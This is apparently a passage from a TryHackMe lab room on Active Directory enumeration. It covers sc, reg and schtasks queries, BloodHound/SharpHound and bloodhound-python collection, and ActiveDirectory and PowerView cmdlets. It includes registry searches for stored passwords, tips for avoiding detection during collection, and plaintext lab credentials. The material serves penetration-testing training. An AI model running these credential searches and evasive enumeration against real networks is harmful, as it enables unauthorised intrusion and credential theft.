[...]`Alternatively, because it will return a very long list, you might want to filter out the output, for example, sc query state= all | find "Keyword". Once you obtain the service name, you can use sc qc <ServiceName> to discover the service name. Note that you need the service name for sc qc to work.

`sc query state= all | find "Keyword"``sc qc <ServiceName>``sc qc`
```text
C:\>sc query state= all | find "DHCP"
SERVICE_NAME: DHCP

C:\>sc qc DHCP
[SC] QueryServiceConfig SUCCESS

SERVICE_NAME: DHCP
        TYPE               : 20  WIN32_SHARE_PROCESS
        START_TYPE         : 2   AUTO_START
        ERROR_CONTROL      : 1   NORMAL
        BINARY_PATH_NAME   : C:\Windows\system32\svchost.exe -k LocalServiceNetworkRestricted -p
        LOAD_ORDER_GROUP   : TDI
        TAG                : 0
        DISPLAY_NAME       : DHCP Client
        DEPENDENCIES       : NSI
                           : Afd
        SERVICE_START_NAME : NT Authority\LocalService
```

`C:\>sc query state= all | find "DHCP"
SERVICE_NAME: DHCP

C:\>sc qc DHCP
[SC] QueryServiceConfig SUCCESS

SERVICE_NAME: DHCP
        TYPE               : 20  WIN32_SHARE_PROCESS
        START_TYPE         : 2   AUTO_START
        ERROR_CONTROL      : 1   NORMAL
        BINARY_PATH_NAME   : C:\Windows\system32\svchost.exe -k LocalServiceNetworkRestricted -p
        LOAD_ORDER_GROUP   : TDI
        TAG                : 0
        DISPLAY_NAME       : DHCP Client
        DEPENDENCIES       : NSI
                           : Afd
        SERVICE_START_NAME : NT Authority\LocalService`As you can see, the SERVICE_START_NAME reveals the name of the service account that started the DHCP service.

`SERVICE_START_NAME``DHCP`
## Watching the Environment and Registry

The last point in this task covers persistent system configuration, particularly environment variables and the Windows Registry.

We’ve already visited the amount of information available to us via the set command. From the attacker’s perspective, the environment variables, such as JAVA_HOME, reveal hints about installed software, applications, and development tools.

`JAVA_HOME`The Windows Registry can hold a myriad of information about the system’s activities. However, it is enormous and unrealistic to go through all its keys and values. We will mention a few points that might be worth checking.


### Saved Auto-Logon Credentials

After booting, servers and systems are locked until a user manually enters the login credentials. In the case of a misconfigured or testing system, the credentials for auto-logon might be saved. If this is the case, they can be found under HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon. You might want to check DefaultPassword if saved and AutoAdminLogon if set to 1. You can search for the value you want using reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v keyword the following:

`HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon``DefaultPassword``AutoAdminLogon``reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v keyword`
```text
C:\> reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUsername

HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon
    DefaultUsername    REG_SZ    Strategos
```

`C:\> reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUsername

HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon
    DefaultUsername    REG_SZ    Strategos`If saved, the password will be in plaintext.

Another interesting Registry location is HKLM\Security\Cache; however, this one requires administrator access; moreover, the credentials will be hashed and require cracking.

`HKLM\Security\Cache`
### Installed Applications

You can run reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall to quickly get a list of installed applications. This list can be handy, especially if you find a server with known default credentials. In this approach, we assume that you have command-line access and don’t have access to the Control Panel.

`reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall`
```text
tryhackme\asrepuser1@WRK C:\> reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall

HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\AddressBook
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\Connection Manager
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\DirectDrawEx
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\DXM_Runtime
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\Fontcore
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\IE40
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\IE4Data
```

`tryhackme\asrepuser1@WRK C:\> reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall

HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\AddressBook
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\Connection Manager
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\DirectDrawEx
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\DXM_Runtime
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\Fontcore
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\IE40
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\IE4Data`
### Searching the Registry

There are many other things that you might discover from the register. We end the registry section with the following command to search the registry for a specific keyword. For example, to search the registry for password, you can use:

`password`reg query HKLM /f "password" /t REG_SZ /s

`reg query HKLM /f "password" /t REG_SZ /s`
## Scheduled Tasks

One more thing to consider before finishing this part is the scheduled tasks. You can list all scheduled tasks using schtasks /query. On a side note, you can use schtasks to create a new scheduled task using /create or run an existing scheduled task with /run.

`schtasks /query``schtasks``/create``/run`Use an SSH client to connect to the Workstation with the IP address 10.211.12.20. Use the following domain account credentials:

How many domain user accounts are there?

What is the full name of the user rduke?

`rduke`How many local user accounts are there on the WRK machine?

How many domain groups are there?


# Task 4
Enumeration With BloodHound

BloodHound remains the most potent tool for Active Directory (AD) enumeration, revolutionising the field since its release in 2016. Initially developed by SpecterOps, it introduced a graph-based perspective to AD security — a fundamental shift that has since been embraced by attackers and defenders alike.


### A Brief History

For years, red teamers -and, unfortunately, attackers- had the advantage of visibility into complex AD relationships. BloodHound’s introduction changed everything by enabling security professionals to map permissions, group memberships, and trust relationships in a graph rather than relying on isolated lists.

A now-famous phrase best captures this shift:

“Defenders think in lists. Attackers think in graphs.” — John Lambert.

Defenders traditionally worked with static lists, like a list of Domain Admins or servers. In contrast, attackers exploited the hidden relationships between users, groups, and computers — relationships that only became visible through graph analysis.

Microsoft recognised the tool’s effectiveness, ultimately integrating similar graph-based methodologies into Defender for Identity.


### The Two-Stage Attack Model

BloodHound empowered a new two-stage approach to attacking Active Directory environments:

Stage 1: Enumeration

Attackers deploy data collectors (like SharpHound or BloodHound-python) to gather information about the AD structure, including user sessions, group memberships, access control lists (ACLs), and delegation settings. Even if detected early by the blue team, attackers now possess enough offline data to build a complete attack graph.

Stage 2: Targeted Attack

Using BloodHound offline, attackers identify precise, efficient paths to their goals (e.g., obtaining Domain Admin privileges). When they re-enter the environment, they can move laterally and escalate privileges within minutes, often faster than the blue team can respond to the first alert.

This ability to plan attacks offline based on detailed relationship mapping made BloodHound an indispensable tool for offence and proactive defence.


### Evolution and Modern Capabilities

- Azure support: BloodHound now includes AzureHound, which allows the enumeration of Azure Entra ID environments and traditional on-prem AD.
- New attack primitives: Updates have added detection of attack paths involving techniques like Resource-Based Constrained Delegation (RBCD) through primitives such as AddAllowedToAct and AllowedToAct.
- Advanced analysis algorithms: Techniques like the Butterfly algorithm offer improved risk scoring and prioritisation, enabling users to understand the impact of relationships and vulnerabilities better.

`AddAllowedToAct``AllowedToAct`These enhancements allow BloodHound to tackle even larger, hybrid (cloud/on-prem) environments with much greater efficiency and depth.


### Defender’s Perspective

Today, defenders leverage BloodHound (and BloodHound Enterprise) to proactively identify misconfigurations, excessive privileges, and risky access pathways before attackers can exploit them.

By continuously mapping and monitoring AD relationships, defenders can harden their environments against standard and advanced attack techniques, making BloodHound a tool for both attack and defense.


## Data Collection

You’ll often hear users mention SharpHound and BloodHound-python interchangeably. However, it’s important to note that they’re not the same. SharpHound is specifically the data collection component of BloodHound. It gathers Active Directory (AD) information, which BloodHound then visualises in attack graphs. Therefore, understanding SharpHound’s capabilities is crucial before we analyse graphs in BloodHound.


### Understanding SharpHound

SharpHound is the official BloodHound data collector, written in C#. It enumerates key AD elements such as:

- Group memberships
- Session data
- Access Control Lists (ACLs)
- Domain trusts
- Privileged relationships (like local administrator rights)


### Types of SharpHound Collectors

- SharpHound.exe: This is a Windows executable designed for standard enumeration on domain-joined Windows machines. Due to its versatility and robust functionality, it is currently the recommended method.
- AzureHound.ps1: A PowerShell script focused specifically on Azure Entra ID environments. It enables enumerating cloud-specific configurations and identities seamlessly into hybrid AD scenarios.
- SharpHound.ps1 (Deprecated): Previously a PowerShell variant used for stealth operations, it is particularly useful for loading scripts directly into memory to avoid antivirus detection. However, recent releases have discontinued support, favouring the executable and Python-based approaches.

`SharpHound.exe``AzureHound.ps1``SharpHound.ps1`
### BloodHound.py (Python Collector)

Beyond SharpHound, there’s also the Python-based collector known as BloodHound.py. Ideal for Linux-based systems or environments where Python is preferred, BloodHound.py can enumerate AD domains without requiring Windows-specific tooling. It supports authentication through credentials, NTLM hashes, or Kerberos tickets, and outputs JSON or compressed ZIP files compatible with BloodHound’s GUI.

`BloodHound.py`Note: Your BloodHound and SharpHound versions must match for the best results. Updates to BloodHound usually mean older SharpHound results cannot be ingested. Additionally, while BloodHound.py is widely used for Linux-based environments, the BloodHound development team does not officially support it.


### Executing SharpHound

When conducting an assessment on Windows, we can run SharpHound on a domain-joined Windows machine; however, please note that the binary can be blocked by Windows Defender. You can run it on the Windows command line, as shown below.


```text
C:\> .\SharpHound.exe --CollectionMethods All --Domain tryhackme.loc --ExcludeDCs
```

`C:\> .\SharpHound.exe --CollectionMethods All --Domain tryhackme.loc --ExcludeDCs`Parameters explained:

- --CollectionMethods All: Specifies that all data collection methods should be used
- --Domain tryhackme.loc: Targets the specified domain for data collection
- --ExcludeDCs: Excludes domain controllers from the collection process to reduce detection risk

`--CollectionMethods All``--Domain tryhackme.loc``--ExcludeDCs`
## Using BloodHound.py

You can use a Linux system if you don’t have access to a domain-joined Windows machine. In this case, we will be running the bloodhound-python. The command is shown in the terminal below:

`bloodhound-python`
```text
root@attackbox:~# bloodhound-python -u asrepuser1 -p qwerty123! -d tryhackme.loc -ns 10.211.12.10 -c All --zip
INFO: Found AD domain: tryhackme.loc
INFO: Getting TGT for user
WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: [Errno Connection error (tryhackme.loc:88)] [Errno -2] Name or service not known
INFO: Connecting to LDAP server: dc.tryhackme.loc
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 2 computers
INFO: Connecting to LDAP server: dc.tryhackme.loc
INFO: Found 32 users
INFO: Found 58 groups
INFO: Found 5 gpos
INFO: Found 15 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: WRK.tryhackme.loc
INFO: Querying computer: DC.tryhackme.loc
INFO: Done in 00M 02S
INFO: Compressing output into 20250519140049_bloodhound.zip
```

`root@attackbox:~# bloodhound-python -u asrepuser1 -p qwerty123! -d tryhackme.loc -ns 10.211.12.10 -c All --zip
INFO: Found AD domain: tryhackme.loc
INFO: Getting TGT for user
WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: [Errno Connection error (tryhackme.loc:88)] [Errno -2] Name or service not known
INFO: Connecting to LDAP server: dc.tryhackme.loc
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 2 computers
INFO: Connecting to LDAP server: dc.tryhackme.loc
INFO: Found 32 users
INFO: Found 58 groups
INFO: Found 5 gpos
INFO: Found 15 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: WRK.tryhackme.loc
INFO: Querying computer: DC.tryhackme.loc
INFO: Done in 00M 02S
INFO: Compressing output into 20250519140049_bloodhound.zip`- -u username: Specifies the username for authentication
- -p password: Specifies the password for authentication
- -d tryhackme.loc: Targets the specified domain for data collection
- -ns: Specifies the IP address of a DNS server
- -c All: Uses all available collection methods
- --zip: Compresses the output into a ZIP archive for easy import into BloodHound

`-u username``-p password``-d tryhackme.loc``-ns``-c All``--zip`Notice that the last line tells us the compressed file’s name containing our output. In the next step, we will log in at BloodHound-CE to import and ingest this zip file.

`zip`
### Operational Security Considerations

When conducting assessments, be aware that data collection tools like SharpHound and BloodHound.py may trigger security alerts. To minimise detection:

- Use the --ExcludeDCs flag to avoid querying domain controllers
- Employ stealthier collection methods, such as DCOnly, to limit interactions with sensitive systems
- Run collectors from systems with appropriate antivirus exclusions or non-domain-joined machines using the runas command with the /netonly flag to authenticate without joining the domain

`DCOnly``runas``/netonly`Please always make sure you have proper authorisation before conducting such activities.


## Accessing BloodHound-CE

BloodHound-CE now runs as a web application, typically hosted on a different machine. To access it:

1. Open a browser on your AttackBox or host machine
2. Navigate to the BloodHound-CE server’s IP and port (we already set this up on http://10.211.12.100:8080).
3. Log in using the credentials:

`http://10.211.12.100:8080`- Username: admin
- Password: weU^BjZr33OIWsC^

`admin``weU^BjZr33OIWsC^`![Image](images/img2.png)


## Importing Collection Data

After logging in and ensuring you have generated a ZIP file for ingestion (for example, by running SharpHound or bloodhound-python with the --zip flag), follow these steps:

1. Go to the Administration tab in the left-hand navigation menu
2. Scroll to the File Ingest section
3. Upload your ZIP file directly through the browser

![Image](images/img3.png)


## Exploring BloodHound Data

Click on the Explore tab to view the visual Active Directory graph.

- Nodes: Represent users, computers, groups, etc.
- Edges: Represent relationships and permissions between nodes.

![Image](images/img4.png)


## Searching for Nodes

1. Use the search bar at the top to find the ASREPUSER1 user account
2. Click the node to view its properties

![Image](images/img5.png)


## Node Information Breakdown

- Object information – summary details of the object, such as name, type, and domain
- Sessions – active logon sessions associated with the object
- Member of – AD groups the object belongs to
- Local admin privileges – machines where the object has local administrator rights
- Execution privileges – rights such as RDP or equivalent permissions
- Outbound object control – rights the object has over other objects
- Inbound object control – rights other objects have over this object

Click the number next to a section to expand it.


## Using Built-in Queries

To use BloodHound’s built-in queries:

1. Click Cypher in the top menu
2. Click the folder icon to browse prebuilt queries (e.g., “All Domain Admins”)

![Image](images/img6.png)

Built-in queries


## Attack Path Discovery

1. Click the Pathfinding button in the top bar
2. Set EMPANADAL0V3R as the Start Node
3. Set a target (e.g., Tier 1 ADMINS) as the End Node
4. Run the search with the desired edge filters

`EMPANADAL0V3R``Tier 1 ADMINS`If a path exists, BloodHound will map it out visually. If not, it may be due to missing or incomplete data.


## Benefits and Limitations

The benefits of BloodHound-CE are its web-based interface, clear attack path visualisations, and deep insight into AD relationships. However, it should be noted that SharpHound collection is noisy and can trigger AV/EDR alerts.

In brief, BloodHound-CE is an essential tool for penetration testers. It visualises AD relationships and helps uncover privilege escalation paths. Get hands-on to build familiarity.

What is the distinguishedName value of the asrepuser1 account?

According to the "All Domain Admins" query, how many users are part of the Domain Admins group?

What is the type of relationship (edge) between the DRGONZ0 account and the DOMAIN ADMINS group?


# Task 5
Enumeration With PowerShell’s ActiveDirectory and PowerView Modules

In Task 3, we relied heavily on the command prompt. Although the command prompt is quite useful, we can be more efficient if we have access to Windows PowerShell. This task is divided into two parts. In the first part, we explore the official ActiveDirectory module, while in the second part, we use the PowerView module from the PowerSploit framework.

`ActiveDirectory``PowerView`
## Enumeration With the ActiveDirectory Module

The ActiveDirectory module is available on domain controllers. For other workstations and servers, you need to download Remote Server Administration Tools (RSAT) for Windows. Alternatively, certain repositories make the ActiveDirectory module available for easy installation without installing the whole RSAT.

To follow along, use the Terminal on the AttackBox to ssh into the Workstation with the IP address 10.211.12.20. We will use the following credentials:

`ssh``10.211.12.20`- Username: asrepuser1
- Password: qwerty123!

`asrepuser1``qwerty123!`Connecting over SSH is shown in the terminal below.


```text
user@tryhackme:~# ssh asrepuser1@10.211.12.20
asrepuser1@10.211.12.20's password: 

Microsoft Windows [Version 10.0.17763.737]
(c) 2018 Microsoft Corporation. All rights reserved.

tryhackme\asrepuser1@WRK C:\Users\asrepuser1>
```

`user@tryhackme:~# ssh asrepuser1@10.211.12.20
asrepuser1@10.211.12.20's password: 

Microsoft Windows [Version 10.0.17763.737]
(c) 2018 Microsoft Corporation. All rights reserved.

tryhackme\asrepuser1@WRK C:\Users\asrepuser1>`Then we need to start Windows PowerShell by executing powershell. Note that the PowerShell prompt starts with PS. The change from the Command Prompt to Windows PowerShell is shown in the terminal below.

`powershell``PS`
```text
C:\Users\asrepuser1>powershell
Windows PowerShell 
Copyright (C) Microsoft Corporation. All rights reserved.

PS C:\Users\asrepuser1>
```

`C:\Users\asrepuser1>powershell
Windows PowerShell 
Copyright (C) Microsoft Corporation. All rights reserved.

PS C:\Users\asrepuser1>`To get started, check if the module is available; you can confirm by running Get-Module -ListAvailable ActiveDirectory in PowerShell. If it is available, you can easily import it using Import-Module ActiveDirectory. This is shown in the terminal below.

`Get-Module -ListAvailable ActiveDirectory``Import-Module ActiveDirectory`
```text
PS C:\Users\asrepuser1> Import-Module ActiveDirectory
PS C:\Users\asrepuser1>
```

`PS C:\Users\asrepuser1> Import-Module ActiveDirectory
PS C:\Users\asrepuser1>`
### User Enumeration

You can get all users by running Get-ADUser -Filter * and watching PowerShell dump all accounts on your screen.

`Get-ADUser -Filter *`
```text
PS C:\Users\asrepuser1> Get-ADUser -Filter * 


DistinguishedName : CN=Administrator,CN=Users,DC=tryhackme,DC=loc 
Enabled           : True
GivenName         : 
Name              : Administrator
ObjectClass       : user
ObjectGUID        : dafecc0e-a826-483b-a12d-b253596507af
SamAccountName    : Administrator
SID               : S-1-5-21-1966530601-3185510712-10604624-500   
Surname           : 
UserPrincipalName : 
[...]
```

`PS C:\Users\asrepuser1> Get-ADUser -Filter * 


DistinguishedName : CN=Administrator,CN=Users,DC=tryhackme,DC=loc 
Enabled           : True
GivenName         : 
Name              : Administrator
ObjectClass       : user
ObjectGUID        : dafecc0e-a826-483b-a12d-b253596507af
SamAccountName    : Administrator
SID               : S-1-5-21-1966530601-3185510712-10604624-500   
Surname           : 
UserPrincipalName : 
[...]`You can get any user’s details by running Get-ADUser -Identity <username>; if you want to list all this user’s properties, you can expand your command to Get-ADUser -Identity <username> -Properties * to get pages of information about the account in question.

`Get-ADUser -Identity <username>``Get-ADUser -Identity <username> -Properties *`To get more concise information, you can pick the properties that are most interesting to you. For example, LastLogonDate tells you whether the account is idle, MemberOf reveals its groups, Description might contain juicy information, while Title can reveal the job role.

`LastLogonDate``MemberOf``Description``Title`
```text
PS C:\> Get-ADUser -Identity Administrator -Properties LastLogonDate,MemberOf,Title,Description,PwdLastSet


Description       : Built-in account for administering the computer/domain
DistinguishedName : CN=Administrator,CN=Users,DC=tryhackme,DC=loc
Enabled           : True
GivenName         :
LastLogonDate     : 14/05/2025 15:36:39
MemberOf          : {CN=Group Policy Creator Owners,CN=Users,DC=tryhackme,DC=loc, CN=Domain Admins,CN=Users,DC=tryhackme,DC=loc, CN=Enterprise
                    Admins,CN=Users,DC=tryhackme,DC=loc, CN=Schema Admins,CN=Users,DC=tryhackme,DC=loc...}
Name              : Administrator
ObjectClass       : user
ObjectGUID        : dafecc0e-a826-483b-a12d-b253596507af
PwdLastSet        : 133905008516238984
SamAccountName    : Administrator
SID               : S-1-5-21-1966530601-3185510712-10604624-500
Surname           :
Title             :
UserPrincipalName :
```

`PS C:\> Get-ADUser -Identity Administrator -Properties LastLogonDate,MemberOf,Title,Description,PwdLastSet


Description       : Built-in account for administering the computer/domain
DistinguishedName : CN=Administrator,CN=Users,DC=tryhackme,DC=loc
Enabled           : True
GivenName         :
LastLogonDate     : 14/05/2025 15:36:39
MemberOf          : {CN=Group Policy Creator Owners,CN=Users,DC=tryhackme,DC=loc, CN=Domain Admins,CN=Users,DC=tryhackme,DC=loc, CN=Enterprise
                    Admins,CN=Users,DC=tryhackme,DC=loc, CN=Schema Admins,CN=Users,DC=tryhackme,DC=loc...}
Name              : Administrator
ObjectClass       : user
ObjectGUID        : dafecc0e-a826-483b-a12d-b253596507af
PwdLastSet        : 133905008516238984
SamAccountName    : Administrator
SID               : S-1-5-21-1966530601-3185510712-10604624-500
Surname           :
Title             :
UserPrincipalName :`Furthermore, you can filter your output based on specific criteria. For instance, to find accounts with admin in them, you can issue Get-ADUser -Filter "Name -like '*admin*'".

`admin``Get-ADUser -Filter "Name -like '*admin*'"`
### Group Enumeration

You can get all groups by running Get-ADGroup -Filter * which will return all the groups created on the Active Directory Domain. Alternatively, you can use Get-ADGroup -Filter * | Select Name to get PowerShell to display only specific fields, such as the group name.

`Get-ADGroup -Filter *``Get-ADGroup -Filter * | Select Name`
```text
PS C:\> Get-ADGroup -Filter * | Select Name

Name
----
Administrators
Users
Guests
Print Operators
Backup Operators
Replicator
Remote Desktop Users
Network Configuration Operators
[...]
```

`PS C:\> Get-ADGroup -Filter * | Select Name

Name
----
Administrators
Users
Guests
Print Operators
Backup Operators
Replicator
Remote Desktop Users
Network Configuration Operators
[...]`You can get all members of a group using Get-ADGroupMember -Identity "Group Name". For example, Get-ADGroupMember -Identity "Remote Management Users" will show you accounts that belong to the Remote Management Users group, while Get-ADGroupMember -Identity "Domain Admins" will reveal accounts with Domain Admins privileges.

`Get-ADGroupMember -Identity "Group Name"``Get-ADGroupMember -Identity "Remote Management Users"``Get-ADGroupMember -Identity "Domain Admins"`
### Computer Enumeration

Enumerating computers is also similar, and you can guess it by now. Get-ADComputer -Filter * will reveal all computer accounts; furthermore, you can specify the fields you want to show by piping the output via Select. For instance, Get-ADComputer -Filter * | Select Name, OperatingSystem will only display the computer name and operating system.

`Get-ADComputer -Filter *``Select``Get-ADComputer -Filter * | Select Name, OperatingSystem`
### Other Examples

The ActiveDirectory PowerShell module offers many other commands. For instance, Get-ADDefaultDomainPasswordPolicy will reveal the password policy enforced in the domain. The terminal output below provides an example.

`Get-ADDefaultDomainPasswordPolicy`
```text
PS C:\> Get-ADDefaultDomainPasswordPolicy


ComplexityEnabled           : True
DistinguishedName           : DC=tryhackme,DC=loc
LockoutDuration             : 00:30:00
LockoutObservationWindow    : 00:30:00
LockoutThreshold            : 0
MaxPasswordAge              : 42.00:00:00
MinPasswordAge              : 1.00:00:00
MinPasswordLength           : 7
objectClass                 : {domainDNS}
objectGuid                  : 4bd7e370-1577-4ab2-894c-ea0781ea33f9
PasswordHistoryCount        : 24
ReversibleEncryptionEnabled : False
```

`PS C:\> Get-ADDefaultDomainPasswordPolicy


ComplexityEnabled           : True
DistinguishedName           : DC=tryhackme,DC=loc
LockoutDuration             : 00:30:00
LockoutObservationWindow    : 00:30:00
LockoutThreshold            : 0
MaxPasswordAge              : 42.00:00:00
MinPasswordAge              : 1.00:00:00
MinPasswordLength           : 7
objectClass                 : {domainDNS}
objectGuid                  : 4bd7e370-1577-4ab2-894c-ea0781ea33f9
PasswordHistoryCount        : 24
ReversibleEncryptionEnabled : False`You can check the various commands available via the official ActiveDirectory PowerShell module documentation
(opens in new tab)
.


## Enumeration With PowerView


### What is PowerView?

In Task 3, we explored various Windows built-in tools such as net and whoami. In this task, we will explore PowerView, which is part of the PowerSploit framework
(opens in new tab)
. This framework is written in PowerShell and can be used for various tasks, from enumerating users to discovering trust relationships. For your convenience, the PowerSploit framework is available in C:\Users\asrepuser1\Downloads\PowerSploit-master. Its directory structure gives you an idea of the various tools you can find within it, as shown below:

`net``whoami``C:\Users\asrepuser1\Downloads\PowerSploit-master`
```text
PS C:\Users\asrepuser1\Downloads\PowerSploit-master> tree
Folder PATH listing
Volume serial number is AC34-24B4
C:.
├───AntivirusBypass
├───CodeExecution
│   └───Invoke-ReflectivePEInjection_Resources
├───docs
│   ├───AntivirusBypass
│   ├───CodeExecution
│   ├───Mayhem
│   ├───Persistence
│   ├───Privesc
│   ├───Recon
│   └───ScriptModification
├───Exfiltration
│   ├───LogonUser
│   └───NTFSParser
├───Mayhem
├───Persistence
├───Privesc
├───Recon
│   └───Dictionaries
├───ScriptModification
└───Tests
```

`PS C:\Users\asrepuser1\Downloads\PowerSploit-master> tree
Folder PATH listing
Volume serial number is AC34-24B4
C:.
├───AntivirusBypass
├───CodeExecution
│   └───Invoke-ReflectivePEInjection_Resources
├───docs
│   ├───AntivirusBypass
│   ├───CodeExecution
│   ├───Mayhem
│   ├───Persistence
│   ├───Privesc
│   ├───Recon
│   └───ScriptModification
├───Exfiltration
│   ├───LogonUser
│   └───NTFSParser
├───Mayhem
├───Persistence
├───Privesc
├───Recon
│   └───Dictionaries
├───ScriptModification
└───Tests`PowerView is a PowerShell tool for domain enumeration. It is like an evolution of tools such as net user and net group. Note that this task assumes that it is already downloaded and available to you, or at least the PowerView.ps1 script. You can find it in the Recon directory of the PowerSploit framework, i.e., in C:\Users\asrepuser1\Downloads\PowerSploit-master\Recon.

`net user``net group``PowerView.ps1``Recon``C:\Users\asrepuser1\Downloads\PowerSploit-master\Recon`Let’s begin by starting PowerShell, going to the folder where PowerSploit is available, and then going to the Recon folder. Next, we issue Import-Module .\PowerView.ps1. A successful import of the module means no error message is displayed, as shown in the terminal below. With the PowerView module loaded, we can issue commands such as Get-DomainUser or Get-DomainUser to dump all the domain users.

`Import-Module .\PowerView.ps1``Get-DomainUser`
```text
PS C:\Users\asrepuser1\Downloads\PowerSploit-master\Recon> Import-Module .\PowerView.ps1 
PS C:\Users\asrepuser1\Downloads\PowerSploit-master\Recon> Get-DomainUser 

logoncount             : 101
badpasswordtime        : 01/05/2025 12:59:29
description            : Built-in account for administering the computer/domain
distinguishedname      : CN=Administrator,CN=Users,DC=tryhackme,DC=loc
objectclass            : {top, person, organizationalPerson, user}
lastlogontimestamp     : 14/05/2025 15:36:39
name                   : Administrator
objectsid              : S-1-5-21-1966530601-3185510712-10604624-500
samaccountname         : Administrator
logonhours             : {255, 255, 255, 255...}
admincount             : 1
codepage               : 0
samaccounttype         : USER_OBJECT
accountexpires         : 01/01/1601 00:00:00
countrycode            : 0
whenchanged            : 14/05/2025 14:36:39
instancetype           : 4
objectguid             : dafecc0e-a826-483b-a12d-b253596507af
lastlogon              : 16/05/2025 20:50:57
lastlogoff             : 01/01/1601 00:00:00
objectcategory         : CN=Person,CN=Schema,CN=Configuration,DC=tryhackme,DC=loc
dscorepropagationdata  : {02/04/2025 15:49:41, 02/04/2025 15:49:41, 02/04/2025 15:14:22, 01/01/1601 18:12:16}
memberof               : {CN=Group Policy Creator Owners,CN=Users,DC=tryhackme,DC=loc, CN=Domain Admins,CN=Users,DC=tryhackme,DC=loc, CN=Enterprise  
                         Admins,CN=Users,DC=tryhackme,DC=loc, CN=Schema Admins,CN=Users,DC=tryhackme,DC=loc...}
whencreated            : 02/04/2025 15:13:15
iscriticalsystemobject : True
badpwdcount            : 0
cn                     : Administrator
useraccountcontrol     : NORMAL_ACCOUNT, DONT_EXPIRE_PASSWORD
usncreated             : 8196
primarygroupid         : 513
pwdlastset             : 30/04/2025 16:34:11
usnchanged             : 81962
[...]
```

`PS C:\Users\asrepuser1\Downloads\PowerSploit-master\Recon> Import-Module .\PowerView.ps1 
PS C:\Users\asrepuser1\Downloads\PowerSploit-master\Recon> Get-DomainUser 

logoncount             : 101
badpasswordtime        : 01/05/2025 12:59:29
description            : Built-in account for administering the computer/domain
distinguishedname      : CN=Administrator,CN=Users,DC=tryhackme,DC=loc
objectclass            : {top, person, organizationalPerson, user}
lastlogontimestamp     : 14/05/2025 15:36:39
name                   : Administrator
objectsid              : S-1-5-21-1966530601-3185510712-10604624-500
samaccountname         : Administrator
logonhours             : {255, 255, 255, 255...}
admincount             : 1
codepage               : 0
samaccounttype         : USER_OBJECT
accountexpires         : 01/01/1601 00:00:00
countrycode            : 0
whenchanged            : 14/05/2025 14:36:39
instancetype           : 4
objectguid             : dafecc0e-a826-483b-a12d-b253596507af
lastlogon              : 16/05/2025 20:50:57
lastlogoff             : 01/01/1601 00:00:00
objectcategory         : CN=Person,CN=Schema,CN=Configuration,DC=tryhackme,DC=loc
dscorepropagationdata  : {02/04/2025 15:49:41, 02/04/2025 15:49:41, 02/04/2025 15:14:22, 01/01/1601 18:12:16}
memberof               : {CN=Group Policy Creator Owners,CN=Users,DC=tryhackme,DC=loc, CN=Domain Admins,CN=Users,DC=tryhackme,DC=loc, CN=Enterprise  
                         Admins,CN=Users,DC=tryhackme,DC=loc, CN=Schema Admins,CN=Users,DC=tryhackme,DC=loc...}
whencreated            : 02/04/2025 15:13:15
iscriticalsystemobject : True
badpwdcount            : 0
cn                     : Administrator
useraccountcontrol     : NORMAL_ACCOUNT, DONT_EXPIRE_PASSWORD
usncreated             : 8196
primarygroupid         : 513
pwdlastset             : 30/04/2025 16:34:11
usnchanged             : 81962
[...]`Since the list is long, you might want to filter the output based on username. For example, to display usernames with admin inside them, we can specify *admin*.

`*admin*`
```text
PS C:\Users\asrepuser1\Downloads\PowerSploit-master\Recon> Get-DomainUser *admin*

logoncount             : 101
badpasswordtime        : 01/05/2025 12:59:29
description            : Built-in account for administering the computer/domain
distinguishedname      : CN=Administrator,CN=Users,DC=tryhackme,DC=loc
objectclass            : {top, person, organizationalPerson, user}
lastlogontimestamp     : 14/05/2025 15:36:39
name                   : Administrator
objectsid              : S-1-5-21-1966530601-3185510712-10604624-500
samaccountname         : Administrator
logonhours             : {255, 255, 255, 255...}
admincount             : 1
codepage               : 0
samaccounttype         : USER_OBJECT
